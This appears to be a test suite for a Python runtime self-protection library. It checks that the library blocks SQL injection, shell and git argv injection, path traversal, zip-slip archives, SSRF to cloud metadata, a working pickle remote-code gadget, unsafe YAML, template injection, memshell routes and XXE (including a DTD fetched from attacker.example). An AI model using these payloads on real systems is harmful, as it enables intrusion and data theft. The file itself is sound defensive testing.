"""Live end-to-end tests for `xdr_rasp` against the compiled `libxdr_appsec_ffi` shared library."""

from __future__ import annotations

import ast
import asyncio
import base64
from collections import defaultdict
import concurrent.futures
import ctypes
from dataclasses import dataclass
import datetime
import decimal
import hashlib
import http.server
import io
import json
import os
import pickle
import socket
import sqlite3
import stat
import subprocess
import sys
import tarfile
import tempfile
import threading
import unittest
from unittest import mock
import urllib.parse
import uuid
import zipfile
from collections import Counter, OrderedDict, deque
from pathlib import Path
from typing import Any

# Ensure package root (`planes/app/rasp-python`) is importable under `unittest discover -s .../tests`.
_PKG_ROOT = Path(__file__).resolve().parents[1]
if str(_PKG_ROOT) not in sys.path:
    sys.path.insert(0, str(_PKG_ROOT))

from xdr_rasp import (  # noqa: E402
    EXPECTED_ABI_VERSION,
    ASGIRaspMiddleware,
    AuditHookGuard,
    RaspAgent,
    RaspCircuitIsolated,
    RaspError,
    RaspSecurityBlocked,
    RequestContext,
    RequestScope,
    SafeUnpickler,
    SqlDialect,
    VerdictAction,
    WSGIRaspMiddleware,
    check_command,
    check_file_access,
    check_sql,
    check_ssrf,
    check_template_expr,
    check_xml_payload,
    check_yaml_load,
    check_yaml_unsafe_load,
    current_request,
    discover_library_path,
    parse_traceparent,
    protect_web_app,
    safe_compile,
    safe_create_connection,
    safe_eval,
    safe_exec,
    safe_extract_tar,
    safe_extract_zip,
    safe_loads,
    safe_open,
    safe_popen,
    safe_run,
    safe_system,
    safe_urlopen,
    safe_xml_fromstring,
    safe_yaml_load,
    safe_yaml_load_all,
    wrap_connection,
)
from xdr_rasp.bridge.native import (  # noqa: E402
    _extract_allowed_pickle_modules_from_dsse,
)
from xdr_rasp.context import extract_json_params  # noqa: E402
from xdr_rasp.detectors_vm import is_dangerous_pickle_class  # noqa: E402
from xdr_rasp.sinks_common import ProtectedCursor, detect_dialect  # noqa: E402
import xdr_rasp.sinks_common.filesystem as _fs_mod  # noqa: E402


@dataclass
class _BenignOrderRecord:
    order_id: int
    sku: str
    created_at: datetime.datetime
    total: decimal.Decimal
    trace_uuid: uuid.UUID


class _PosixSystemExploit:
    """Test helper that serializes a real Pickle `__reduce__` targeting `posix.system`."""

    def __reduce__(self) -> tuple[Any, tuple[str]]:
        import posix  # type: ignore[import-not-found]

        return (posix.system, ("id",))


def _make_pickle_proto4_global(module: str, name: str) -> bytes:
    """Builds a minimal Protocol-4 Pickle stream invoking `STACK_GLOBAL(module, name)`."""
    mod_b = module.encode("utf-8")
    name_b = name.encode("utf-8")
    return (
        b"\x80\x04"
        + b"\x8c"
        + bytes((len(mod_b),))
        + mod_b
        + b"\x8c"
        + bytes((len(name_b),))
        + name_b
        + b"\x93."
    )


class _MockRoute:
    def __init__(self, path: str, endpoint: Any) -> None:
        self.path = path
        self.endpoint = endpoint


class _MockStarletteRouter:
    def __init__(self) -> None:
        self.routes: list[Any] = []

    def add_route(self, path: str, endpoint: Any) -> None:
        self.routes.append(_MockRoute(path, endpoint))


class _MockStarletteApp:
    def __init__(self) -> None:
        self.router = _MockStarletteRouter()

    @property
    def routes(self) -> list[Any]:
        return self.router.routes


class _MockFlaskDirectApp:
    def __init__(self) -> None:
        self.view_functions: dict[str, Any] = {}
        self.before_request_funcs: defaultdict[Any, list[Any]] = defaultdict(list)
        self.after_request_funcs: defaultdict[Any, list[Any]] = defaultdict(list)

    def add_url_rule(self, rule: str, endpoint: str = "", view_func: Any = None) -> None:
        self.view_functions[endpoint or rule] = view_func

    def before_request(self, func: Any) -> Any:
        self.before_request_funcs[None].append(func)
        return func


class _MockFlaskApp:
    def __init__(self) -> None:
        self.rules: list[tuple[str, str, Any]] = []
        self.before_hooks: list[Any] = []

    def add_url_rule(self, rule: str, endpoint: str = "", view_func: Any = None) -> None:
        self.rules.append((rule, endpoint, view_func))

    def before_request(self, func: Any) -> Any:
        self.before_hooks.append(func)
        return func


class _MockFastAPIApp:
    def __init__(self) -> None:
        self.api_routes: list[tuple[str, Any]] = []
        self.routes: list[tuple[str, Any]] = []

    def add_api_route(self, path: str, endpoint: Any, **kwargs: Any) -> None:
        self.api_routes.append((path, endpoint))

    def add_route(self, path: str, route: Any, **kwargs: Any) -> None:
        self.routes.append((path, route))


def _make_wsgi_environ(
    *,
    method: str = "GET",
    path: str = "/api/search",
    query: str = "",
    headers: dict[str, str] | None = None,
    body: bytes = b"",
    content_type: str = "",
    remote_addr: str = "203.0.113.10",
) -> dict[str, Any]:
    env: dict[str, Any] = {
        "REQUEST_METHOD": method,
        "PATH_INFO": path,
        "SCRIPT_NAME": "",
        "QUERY_STRING": query,
        "REMOTE_ADDR": remote_addr,
        "SERVER_NAME": "localhost",
        "SERVER_PORT": "8000",
        "wsgi.version": (1, 0),
        "wsgi.url_scheme": "http",
        "wsgi.input": io.BytesIO(body),
        "wsgi.errors": io.StringIO(),
        "wsgi.multithread": True,
        "wsgi.multiprocess": False,
        "wsgi.run_once": False,
    }
    if content_type:
        env["CONTENT_TYPE"] = content_type
    if body:
        env["CONTENT_LENGTH"] = str(len(body))
    for k, v in (headers or {}).items():
        env["HTTP_" + k.upper().replace("-", "_")] = v
    return env


class TestXdrRaspPython(unittest.TestCase):
    """Comprehensive live verification against `target/release/libxdr_appsec_ffi`."""

    # ------------------------------------------------------------------
    # 1. ABI, Lifecycle, Health, Mode Switching & DSSE Tamper Rejection
    # ------------------------------------------------------------------

    def test_01_abi_lifecycle_health_and_policy_modes(self) -> None:
        lib_path = discover_library_path()
        self.assertTrue(lib_path.is_file(), f"missing native library: {lib_path}")

        # Observe-only policy loaded via `allow_unsigned_local_policy`
        obs_policy = json.dumps({"version": 1, "mode": "observe_only"})
        with RaspAgent(
            {
                "service_name": "py-test-svc",
                "allow_unsigned_local_policy": True,
                "initial_policy_json": obs_policy,
            }
        ) as obs_agent:
            self.assertEqual(obs_agent.abi_version(), EXPECTED_ABI_VERSION)
            health = obs_agent.health()
            self.assertEqual(health["appProtectionMode"], "observe_only")
            self.assertEqual(health["healthState"], "active")
            self.assertFalse(health["workloadIsolated"])

            # Attack in observe_only MUST NOT raise, MUST emit would_block OCSF 6002 event
            req = RequestContext(
                request_id="req-obs-1",
                route="/api/login",
                path="/api/login",
                param_values=["' OR '1'='1"],
            )
            verdict = obs_agent.eval_sql(
                "SELECT * FROM users WHERE name = '' OR '1'='1'",
                dialect=SqlDialect.SQLITE,
                parameterized=False,
                req=req,
                raise_on_block=True,
            )
            self.assertEqual(verdict.action, VerdictAction.AUDIT_WOULD_BLOCK)
            self.assertFalse(verdict.should_block)
            self.assertTrue(verdict.emit_event)

            events = obs_agent.pop_events()
            self.assertEqual(len(events), 1)
            self.assertEqual(events[0]["class_uid"], 6002)
            self.assertEqual(events[0]["xdr_rasp"]["protection_mode"], "observe_only")
            self.assertEqual(events[0]["xdr_rasp"]["enforcement_action"], "would_block")

            # Tampered / unsigned DSSE MUST be rejected cleanly without breaking active engine
            unsigned_dsse = json.dumps(
                {
                    "payloadType": "application/vnd.xdr.policy-bundle.v1+json",
                    "payload": "e30=",
                    "signatures": [],
                }
            )
            with self.assertRaises(RaspError):
                obs_agent.apply_policy_dsse(unsigned_dsse)

            tampered_dsse = json.dumps(
                {
                    "payloadType": "application/vnd.xdr.policy-bundle.v1+json",
                    "payload": "eyJwb2xpY3lfdmVyc2lvbiI6Mn0=",
                    "signatures": [{"keyid": "fake", "sig": "AAAA"}],
                }
            )
            with self.assertRaises(RaspError):
                obs_agent.apply_policy_dsse(tampered_dsse)

            # Active policy remains intact after rejected DSSE attempts
            self.assertEqual(obs_agent.health()["appProtectionMode"], "observe_only")

        # Handle closed cleanly on context exit; subsequent eval fails open safely
        self.assertTrue(obs_agent.is_closed)

        # Enforcing policy blocks even low-confidence / untainted dangerous argv gadgets
        enf_policy = json.dumps({"version": 1, "mode": "enforcing"})
        with RaspAgent(
            {
                "service_name": "py-test-enforcing",
                "allow_unsigned_local_policy": True,
                "initial_policy_json": enf_policy,
            }
        ) as enf_agent:
            self.assertEqual(enf_agent.health()["appProtectionMode"], "enforcing")
            with self.assertRaises(RaspSecurityBlocked) as ctx_err:
                enf_agent.eval_command(
                    "git",
                    ["clone", "--upload-pack=sh -c id", "https://example.invalid/repo.git"],
                    via_shell=False,
                    raise_on_block=True,
                )
            self.assertEqual(ctx_err.exception.http_status, 403)
            self.assertEqual(ctx_err.exception.rule_id, "cmd.arg_injection")
            self.assertGreaterEqual(enf_agent.health()["totalBlocks"], 1)

    # ------------------------------------------------------------------
    # 2. SQLite Real DB-API: Parameterized Zero-FP, Concat SQLi, ORDER BY
    # ------------------------------------------------------------------

    def test_02_sqlite_dbapi_parameterized_sqli_and_order_by(self) -> None:
        with RaspAgent({"service_name": "py-sql-test"}) as agent:
            raw_conn = sqlite3.connect(":memory:")
            conn = wrap_connection(raw_conn, agent=agent)
            self.assertEqual(conn.dialect, SqlDialect.SQLITE)

            cur = conn.cursor()
            cur.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT)")
            cur.executemany(
                "INSERT INTO users (id, name) VALUES (?, ?)",
                [(1, "alice"), (2, "' OR 1=1 --"), (3, "bob")],
            )
            conn.commit()

            sqli_payload = "' OR 1=1 --"
            req = RequestContext(
                request_id="req-sql-1",
                route="/api/users",
                path="/api/users",
                param_values=[sqli_payload],
            )
            with RequestScope(req):
                # (a) Properly parameterized query with attack payload bound as param SUCCEEDS (zero FP)
                cur.execute("SELECT id, name FROM users WHERE name = ?", (sqli_payload,))
                rows = cur.fetchall()
                self.assertEqual(rows, [(2, "' OR 1=1 --")])
                self.assertGreaterEqual(cur.fast_path_hits, 1)

                # Verify direct Rust SQL evaluation with parameterized=True ALSO allows cleanly
                direct_v = agent.eval_sql(
                    "SELECT id, name FROM users WHERE name = ?",
                    dialect=SqlDialect.SQLITE,
                    parameterized=True,
                    raise_on_block=True,
                )
                self.assertEqual(direct_v.action, VerdictAction.ALLOW)

                # (b) String-concatenated SQLi BLOCKED before executing against SQLite
                with self.assertRaises(RaspSecurityBlocked) as sqli_err:
                    cur.execute(f"SELECT id, name FROM users WHERE name = '{sqli_payload}'")
                self.assertEqual(sqli_err.exception.rule_id, "sql.token_escape")

            # (c) ORDER BY injection BLOCKED, while safe column identifier allowed
            safe_order_req = RequestContext(
                request_id="req-sql-2",
                route="/api/users",
                param_values=["name DESC"],
            )
            with RequestScope(safe_order_req):
                cur.execute("SELECT id, name FROM users ORDER BY name DESC")
                ordered = cur.fetchall()
                self.assertEqual(len(ordered), 3)

            evil_order = "CASE WHEN (1=1) THEN id ELSE name END"
            evil_order_req = RequestContext(
                request_id="req-sql-3",
                route="/api/users",
                param_values=[evil_order],
            )
            with RequestScope(evil_order_req):
                with self.assertRaises(RaspSecurityBlocked) as order_err:
                    cur.execute(f"SELECT id, name FROM users ORDER BY {evil_order}")
                self.assertEqual(order_err.exception.rule_id, "sql.order_by_injection")

                # Even with a bound parameter elsewhere, tainted ORDER BY bypasses fast-path and BLOCKS
                with self.assertRaises(RaspSecurityBlocked) as mixed_err:
                    cur.execute(
                        f"SELECT id, name FROM users WHERE id > ? ORDER BY {evil_order}",
                        (0,),
                    )
                self.assertEqual(mixed_err.exception.rule_id, "sql.order_by_injection")

            conn.close()

    # ------------------------------------------------------------------
    # 3. OS Command Injection (`sh -c "ls; id"`) & Direct `argv[]` Injection
    # ------------------------------------------------------------------

    def test_03_command_shell_and_argv_injection(self) -> None:
        with RaspAgent({"service_name": "py-cmd-test"}) as agent:
            # Benign command succeeds
            proc = safe_run(
                [sys.executable, "-c", "print('ok')"],
                agent=agent,
                capture_output=True,
                text=True,
                check=True,
            )
            self.assertEqual(proc.stdout.strip(), "ok")

            # Shell injection via `sh -c "ls; id"` BLOCKED
            shell_req = RequestContext(
                request_id="req-cmd-1",
                route="/api/diag",
                param_values=["; id"],
            )
            with RequestScope(shell_req):
                with self.assertRaises(RaspSecurityBlocked) as err1:
                    safe_popen(["sh", "-c", "ls; id"], agent=agent)
                self.assertEqual(err1.exception.rule_id, "cmd.shell_injection")

                with self.assertRaises(RaspSecurityBlocked) as err2:
                    safe_system("ls; id", agent=agent)
                self.assertEqual(err2.exception.rule_id, "cmd.shell_injection")

            # Direct argv[] flag injection (`git --upload-pack=...`) BLOCKED
            git_arg = "--upload-pack=sh -c id"
            git_req = RequestContext(
                request_id="req-cmd-2",
                route="/api/git/clone",
                param_values=[git_arg],
            )
            with RequestScope(git_req):
                with self.assertRaises(RaspSecurityBlocked) as err3:
                    safe_popen(
                        ["git", "clone", git_arg, "https://example.invalid/r.git"],
                        agent=agent,
                    )
                self.assertEqual(err3.exception.rule_id, "cmd.arg_injection")

            # Check helper directly as well
            with RequestScope(git_req):
                with self.assertRaises(RaspSecurityBlocked):
                    check_command(["git", "ls-remote", git_arg, "origin"], agent=agent)

    # ------------------------------------------------------------------
    # 4. Path Traversal (`%252e%252e/etc/shadow`) & Real Zip-Slip / Tar-Slip
    # ------------------------------------------------------------------

    def test_04_path_traversal_and_zip_slip(self) -> None:
        with RaspAgent({"service_name": "py-fs-test"}) as agent:
            traversal = "%252e%252e/etc/shadow"
            req = RequestContext(
                request_id="req-fs-1",
                route="/api/download",
                param_values=[traversal],
            )
            with RequestScope(req):
                with self.assertRaises(RaspSecurityBlocked) as path_err:
                    safe_open(traversal, "r", agent=agent)
                self.assertIn(path_err.exception.rule_id, ("path.traversal", "path.sensitive_file"))

                with self.assertRaises(RaspSecurityBlocked):
                    check_file_access(traversal, write=False, agent=agent)

            # Real in-memory Zip-Slip archive extraction BLOCKED
            evil_zip = io.BytesIO()
            with zipfile.ZipFile(evil_zip, "w") as zf:
                zf.writestr("safe.txt", b"hello")
                zf.writestr("../../escaped_zip_slip.txt", b"pwned")
            evil_zip.seek(0)

            with tempfile.TemporaryDirectory() as tmpdir:
                extract_dir = Path(tmpdir) / "unpack"
                with self.assertRaises(RaspSecurityBlocked) as zip_err:
                    safe_extract_zip(evil_zip, extract_dir, agent=agent)
                self.assertEqual(zip_err.exception.rule_id, "path.zip_slip")
                # Atomic pre-validation guarantees neither escaped nor partial files were written
                self.assertFalse((Path(tmpdir).parent / "escaped_zip_slip.txt").exists())
                self.assertFalse((extract_dir / "safe.txt").exists())

                # Benign in-memory ZIP extraction SUCCEEDS
                good_zip = io.BytesIO()
                with zipfile.ZipFile(good_zip, "w") as zf:
                    zf.writestr("sub/readme.txt", b"clean-content")
                good_zip.seek(0)
                extracted = safe_extract_zip(good_zip, extract_dir, agent=agent)
                self.assertEqual(len(extracted), 1)
                self.assertEqual(extracted[0].read_bytes(), b"clean-content")

                # Real in-memory TAR Zip-Slip BLOCKED
                evil_tar = io.BytesIO()
                with tarfile.open(fileobj=evil_tar, mode="w") as tf:
                    data = b"tar-pwned"
                    info = tarfile.TarInfo(name="../../escaped_tar.txt")
                    info.size = len(data)
                    tf.addfile(info, io.BytesIO(data))
                evil_tar.seek(0)
                with self.assertRaises(RaspSecurityBlocked) as tar_err:
                    safe_extract_tar(evil_tar, extract_dir, agent=agent)
                self.assertEqual(tar_err.exception.rule_id, "path.zip_slip")

    # ------------------------------------------------------------------
    # 5. Post-DNS SSRF: IMDS IPv4 & IPv4-mapped IPv6 Blocked, Public IP Allowed
    # ------------------------------------------------------------------

    def test_05_post_dns_ssrf_imds_and_public_ip(self) -> None:
        with RaspAgent({"service_name": "py-ssrf-test"}) as agent:
            # Literal IPv4 IMDS blocked
            with self.assertRaises(RaspSecurityBlocked) as imds_v4:
                check_ssrf(
                    "http://169.254.169.254/latest/meta-data/",
                    resolve_dns=False,
                    resolved_ips=["169.254.169.254"],
                    agent=agent,
                )
            self.assertEqual(imds_v4.exception.rule_id, "ssrf.cloud_imds")

            # IPv4-mapped IPv6 IMDS (`::ffff:169.254.169.254`) blocked
            with self.assertRaises(RaspSecurityBlocked) as imds_v6:
                check_ssrf(
                    "http://[::ffff:169.254.169.254]/latest/meta-data/",
                    resolve_dns=False,
                    resolved_ips=["::ffff:169.254.169.254"],
                    agent=agent,
                )
            self.assertEqual(imds_v6.exception.rule_id, "ssrf.cloud_imds")

            # Simulated DNS Rebinding: benign-looking domain resolving to 169.254.169.254
            def rebind_resolver(
                host: str, port: int, family: int, socktype: int
            ) -> list[Any]:
                return [
                    (
                        socket.AF_INET,
                        socket.SOCK_STREAM,
                        socket.IPPROTO_TCP,
                        "",
                        ("169.254.169.254", port),
                    )
                ]

            with self.assertRaises(RaspSecurityBlocked) as rebind_err:
                safe_create_connection(
                    ("rebind.attacker.example", 80),
                    agent=agent,
                    resolver=rebind_resolver,
                )
            self.assertEqual(rebind_err.exception.rule_id, "ssrf.cloud_imds")

            # Simulated DNS resolving to IPv4-mapped IPv6 IMDS
            def v6_mapped_resolver(
                host: str, port: int, family: int, socktype: int
            ) -> list[Any]:
                return [
                    (
                        socket.AF_INET6,
                        socket.SOCK_STREAM,
                        socket.IPPROTO_TCP,
                        "",
                        ("::ffff:169.254.169.254", port, 0, 0),
                    )
                ]

            with self.assertRaises(RaspSecurityBlocked) as mapped_err:
                check_ssrf(
                    "http://dualstack.attacker.example/token",
                    resolver=v6_mapped_resolver,
                    agent=agent,
                )
            self.assertEqual(mapped_err.exception.rule_id, "ssrf.cloud_imds")

            # Public IP allowed cleanly
            public_verdict = check_ssrf(
                "https://example.com/api",
                resolve_dns=False,
                resolved_ips=["93.184.216.34"],
                agent=agent,
            )
            self.assertEqual(public_verdict.action, VerdictAction.ALLOW)

    # ------------------------------------------------------------------
    # 6. Real Binary Pickle Blocked by BOTH Rust `py_pickle.rs` & `SafeUnpickler.find_class`
    # ------------------------------------------------------------------

    def test_06_pickle_dual_layer_protection_and_benign_success(self) -> None:
        with RaspAgent({"service_name": "py-pickle-test"}) as agent:
            # Generate real protocol-4 binary Pickle calling posix.system('id')
            malicious_payload = pickle.dumps(_PosixSystemExploit(), protocol=4)
            # Also generate protocol-0 Pickle
            malicious_proto0 = pickle.dumps(_PosixSystemExploit(), protocol=0)

            # Layer 1: Rust `py_pickle.rs` raw opcode stream scanner blocks BEFORE unpickling
            with self.assertRaises(RaspSecurityBlocked) as rust_err:
                safe_loads(malicious_payload, agent=agent, scan_raw_bytes=True)
            self.assertEqual(rust_err.exception.rule_id, "python.pickle.rce_opcode")

            with self.assertRaises(RaspSecurityBlocked) as rust_err_p0:
                safe_loads(malicious_proto0, agent=agent, scan_raw_bytes=True)
            self.assertEqual(rust_err_p0.exception.rule_id, "python.pickle.rce_opcode")

            # Layer 2: `SafeUnpickler.find_class` blocks independently even if raw byte scan skipped
            with self.assertRaises(RaspSecurityBlocked) as hook_err:
                SafeUnpickler(io.BytesIO(malicious_payload), agent=agent).load()
            self.assertEqual(hook_err.exception.rule_id, "python.pickle.find_class")

            with self.assertRaises(RaspSecurityBlocked) as hook_err2:
                safe_loads(malicious_payload, agent=agent, scan_raw_bytes=False)
            self.assertEqual(hook_err2.exception.rule_id, "python.pickle.find_class")

            # Benign dict/list Pickle succeeds cleanly
            benign_obj = {
                "service": "orders",
                "items": [1, 2, 3, {"sku": "A-100", "active": True}],
                "total": 42.5,
            }
            benign_bytes = pickle.dumps(benign_obj, protocol=4)
            loaded = safe_loads(benign_bytes, agent=agent)
            self.assertEqual(loaded, benign_obj)

    # ------------------------------------------------------------------
    # 7. YAML, Tainted eval/exec, Jinja2 SSTI, Runtime Memshell Routes, XXE, PEP 578
    # ------------------------------------------------------------------

    def test_07_vm_native_detectors_yaml_ssti_eval_memshell_xxe_audit(self) -> None:
        with RaspAgent({"service_name": "py-vm-test"}) as agent:
            # (a) Unsafe YAML loader blocked; SafeLoader / CSafeLoader allowed
            self.assertEqual(
                check_yaml_load("SafeLoader", "key: value", agent=agent).action,
                VerdictAction.ALLOW,
            )
            self.assertEqual(
                check_yaml_load("CSafeLoader", "key: value", agent=agent).action,
                VerdictAction.ALLOW,
            )
            for unsafe_loader in ("Loader", "FullLoader", "UnsafeLoader", None):
                with self.assertRaises(RaspSecurityBlocked) as yaml_err:
                    check_yaml_load(
                        unsafe_loader,
                        "!!python/object/apply:os.system ['id']",
                        agent=agent,
                    )
                self.assertEqual(yaml_err.exception.rule_id, "python.yaml.unsafe_loader")

            # (b) eval/exec: allowed at startup (outside RequestScope); tainted blocked mid-request
            self.assertEqual(safe_eval("2 + 2", agent=agent), 4)
            ns: dict[str, Any] = {}
            safe_exec("x = 21 * 2", ns, agent=agent)
            self.assertEqual(ns["x"], 42)

            eval_req = RequestContext(
                request_id="req-eval-1",
                route="/api/calc",
                param_values=["__import__('os').popen('id').read()", "10 + 5"],
            )
            with RequestScope(eval_req):
                # Untainted internal literal expression inside request still succeeds
                self.assertEqual(safe_eval("3 * 7", agent=agent), 21)

                # Tainted arithmetic eval blocked (`python.dynamic_code.tainted_eval`)
                # Note: 64B VerdictWire rule_id is 28B fixed (`python.dynamic_code.tainted_`),
                # while full untruncated `python.dynamic_code.tainted_eval` is emitted in OCSF 6002.
                with self.assertRaises(RaspSecurityBlocked) as eval_err:
                    safe_eval("10 + 5", agent=agent)
                self.assertEqual(
                    eval_err.exception.rule_id,
                    "python.dynamic_code.tainted_eval"[:28],
                )

                # Tainted exec without dunders also hits `python.dynamic_code.tainted_eval`
                with self.assertRaises(RaspSecurityBlocked) as exec_err:
                    safe_exec("10 + 5", agent=agent)
                self.assertEqual(
                    exec_err.exception.rule_id,
                    "python.dynamic_code.tainted_eval"[:28],
                )

                # Tainted exec with `__import__` hits SSTI/dunder escape
                with self.assertRaises(RaspSecurityBlocked) as exec_dunder_err:
                    safe_exec("__import__('os').popen('id').read()", agent=agent)
                self.assertEqual(
                    exec_dunder_err.exception.rule_id,
                    "python.ssti.dunder_escape",
                )

            eval_events = agent.pop_events()
            tainted_eval_events = [
                e for e in eval_events
                if e.get("xdr_rasp", {}).get("rule_id") == "python.dynamic_code.tainted_eval"
            ]
            self.assertEqual(
                len(tainted_eval_events),
                1,
                f"expected full rule_id in OCSF 6002 event, got: {eval_events}",
            )

            # (c) Jinja2 SSTI `__subclasses__` / `__globals__` / `__mro__` blocked; benign allowed
            self.assertEqual(
                check_template_expr("{{ user.display_name | upper }}", agent=agent).action,
                VerdictAction.ALLOW,
            )
            for ssti_expr in (
                "{{ ''.__class__.__mro__[1].__subclasses__() }}",
                "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
                "{{ request.application.__builtins__['__import__']('os') }}",
            ):
                with self.assertRaises(RaspSecurityBlocked) as ssti_err:
                    check_template_expr(ssti_expr, agent=agent)
                self.assertEqual(ssti_err.exception.rule_id, "python.ssti.dunder_escape")

            # (d) Runtime Flask & FastAPI dynamic route memshell:
            #     allowed at startup, blocked mid-request + forensic dump staged!
            flask_app = protect_web_app(_MockFlaskApp(), agent=agent)
            fastapi_app = protect_web_app(_MockFastAPIApp(), agent=agent)

            def health_view() -> str:
                return "ok"

            def injected_shell() -> str:
                return "backdoor-memshell"

            # Startup registration succeeds (no active RequestScope)
            flask_app.add_url_rule("/health", "health", health_view)
            flask_app.before_request(health_view)
            fastapi_app.add_api_route("/health", health_view)
            fastapi_app.add_route("/ready", health_view)
            self.assertEqual(len(flask_app.rules), 1)
            self.assertEqual(len(flask_app.before_hooks), 1)
            self.assertEqual(len(fastapi_app.api_routes), 1)
            self.assertEqual(len(fastapi_app.routes), 1)

            # Mid-request dynamic route injection BLOCKED & code staged
            memshell_req = RequestContext(
                request_id="req-memshell-1",
                trace_id="11111111111111111111111111111111",
                span_id="2222222222222222",
                route="/api/upload",
            )
            with RequestScope(memshell_req):
                with self.assertRaises(RaspSecurityBlocked) as flask_err:
                    flask_app.add_url_rule("/cmd", "cmd", injected_shell)
                self.assertEqual(
                    flask_err.exception.rule_id,
                    "python.memshell.dynamic_route"[:28],
                )
                self.assertEqual(len(flask_app.rules), 1)

                with self.assertRaises(RaspSecurityBlocked) as hook_err:
                    flask_app.before_request(injected_shell)
                self.assertEqual(
                    hook_err.exception.rule_id,
                    "python.memshell.dynamic_route"[:28],
                )
                self.assertEqual(len(flask_app.before_hooks), 1)

                with self.assertRaises(RaspSecurityBlocked) as fast_err:
                    fastapi_app.add_api_route("/cmd", injected_shell)
                self.assertEqual(
                    fast_err.exception.rule_id,
                    "python.memshell.dynamic_route"[:28],
                )
                self.assertEqual(len(fastapi_app.api_routes), 1)

                with self.assertRaises(RaspSecurityBlocked) as route_err:
                    fastapi_app.add_route("/cmd2", injected_shell)
                self.assertEqual(
                    route_err.exception.rule_id,
                    "python.memshell.dynamic_route"[:28],
                )
                self.assertEqual(len(fastapi_app.routes), 1)

            self.assertGreaterEqual(agent.health()["stagedDumps"], 1)
            memshell_events = agent.pop_events()
            memshell_hits = [
                e for e in memshell_events
                if e.get("xdr_rasp", {}).get("rule_id") == "python.memshell.dynamic_route"
            ]
            self.assertTrue(memshell_hits, "expected OCSF event for dynamic route memshell")
            self.assertEqual(
                memshell_hits[0]["xdr_rasp"]["rule_id"],
                "python.memshell.dynamic_route",
            )
            self.assertTrue(
                memshell_hits[0]["xdr_rasp"].get("runtime_dump_id"),
                "expected staged runtime_dump_id in memshell OCSF event",
            )

            # (e) XML XXE external entity & external DOCTYPE blocked; benign XML succeeds
            benign_xml = "<order><id>1001</id></order>"
            elem = safe_xml_fromstring(benign_xml, agent=agent)
            self.assertEqual(elem.tag, "order")

            xxe_payload = (
                '<?xml version="1.0"?>'
                '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                "<root>&xxe;</root>"
            )
            with self.assertRaises(RaspSecurityBlocked) as xxe_err:
                check_xml_payload(xxe_payload, agent=agent)
            self.assertEqual(xxe_err.exception.rule_id, "python.xxe.external_entity")

            ext_doctype = '<!DOCTYPE root SYSTEM "http://attacker.example/evil.dtd"><root/>'
            with self.assertRaises(RaspSecurityBlocked) as dtd_err:
                check_xml_payload(ext_doctype, agent=agent)
            self.assertEqual(dtd_err.exception.rule_id, "python.xxe.external_entity")

            with self.assertRaises(RaspSecurityBlocked):
                safe_xml_fromstring(xxe_payload, agent=agent)

            # (f) PEP 578 sys.addaudithook catches unhooked raw pickle.loads & subprocess.Popen mid-request
            malicious_pickle = pickle.dumps(_PosixSystemExploit(), protocol=4)
            audit_req = RequestContext(
                request_id="req-audit-1",
                route="/api/raw",
                param_values=["--upload-pack=sh -c id"],
            )
            with AuditHookGuard(agent):
                with RequestScope(audit_req):
                    with self.assertRaises(RaspSecurityBlocked) as audit_pkl_err:
                        pickle.loads(malicious_pickle)
                    self.assertEqual(
                        audit_pkl_err.exception.rule_id,
                        "python.pickle.find_class",
                    )

                    with self.assertRaises(RaspSecurityBlocked) as audit_cmd_err:
                        subprocess.Popen(
                            ["git", "clone", "--upload-pack=sh -c id", "x"]
                        )
                    self.assertEqual(audit_cmd_err.exception.rule_id, "cmd.arg_injection")

    # ------------------------------------------------------------------
    # 8. WSGI & ASGI Middleware: traceparent -> OCSF 6002, Concurrent 403/200, 503 Isolation
    # ------------------------------------------------------------------

    def test_08_wsgi_and_asgi_middleware_traceparent_concurrency_and_isolation(self) -> None:
        trace_id = "4bf92f3577b34da6a3ce929d0e0e4736"
        span_id = "00f067aa0ba902b7"
        traceparent = f"00-{trace_id}-{span_id}-01"
        self.assertEqual(parse_traceparent(traceparent), (trace_id, span_id))
        self.assertEqual(parse_traceparent("invalid-header"), ("", ""))

        with RaspAgent({"service_name": "py-web-test"}) as agent:
            # --- WSGI Middleware ---
            barrier = threading.Barrier(2, timeout=5)

            def wsgi_app(environ: dict[str, Any], start_response: Any) -> list[bytes]:
                path = environ["PATH_INFO"]
                ctx = current_request()
                assert ctx is not None

                if path == "/api/attack":
                    # Wait for concurrent benign request to run simultaneously
                    barrier.wait()
                    raw_body = environ["wsgi.input"].read()
                    payload = json.loads(raw_body.decode("utf-8"))
                    user_q = payload["q"]
                    agent.eval_sql(
                        f"SELECT * FROM items WHERE title = '{user_q}'",
                        dialect=SqlDialect.POSTGRES,
                        parameterized=False,
                        raise_on_block=True,
                    )
                    start_response("200 OK", [("Content-Type", "text/plain")])
                    return [b"unexpected"]

                # Benign request running concurrently
                barrier.wait()
                agent.eval_sql(
                    "SELECT * FROM items WHERE id = $1",
                    dialect=SqlDialect.POSTGRES,
                    parameterized=True,
                    raise_on_block=True,
                )
                start_response("200 OK", [("Content-Type", "text/plain")])
                return [f"ok:{ctx.trace_id}".encode("utf-8")]

            wrapped_wsgi = WSGIRaspMiddleware(wsgi_app, agent=agent)

            def call_wsgi(env: dict[str, Any]) -> tuple[str, list[tuple[str, str]], bytes]:
                captured: dict[str, Any] = {}

                def start_response(status: str, headers: list[tuple[str, str]], exc_info: Any = None) -> None:
                    captured["status"] = status
                    captured["headers"] = headers

                body = b"".join(wrapped_wsgi(env, start_response))
                return (captured["status"], captured["headers"], body)

            attack_body = json.dumps({"q": "x' OR '1'='1"}).encode("utf-8")
            attack_env = _make_wsgi_environ(
                method="POST",
                path="/api/attack",
                headers={"traceparent": traceparent, "x-request-id": "wsgi-atk-1"},
                body=attack_body,
                content_type="application/json",
            )
            benign_env = _make_wsgi_environ(
                method="GET",
                path="/api/health",
                query="item=book",
                headers={"traceparent": f"00-{'a' * 32}-{'b' * 16}-01"},
            )

            with concurrent.futures.ThreadPoolExecutor(max_workers=2) as pool:
                fut_attack = pool.submit(call_wsgi, attack_env)
                fut_benign = pool.submit(call_wsgi, benign_env)
                atk_status, _, atk_resp = fut_attack.result(timeout=5)
                ok_status, _, ok_resp = fut_benign.result(timeout=5)

            self.assertTrue(atk_status.startswith("403 "), f"expected 403, got {atk_status}")
            atk_json = json.loads(atk_resp.decode("utf-8"))
            self.assertEqual(atk_json["error"], "request_blocked")
            self.assertEqual(atk_json["rule_id"], "sql.token_escape")

            self.assertTrue(ok_status.startswith("200 "), f"expected 200, got {ok_status}")
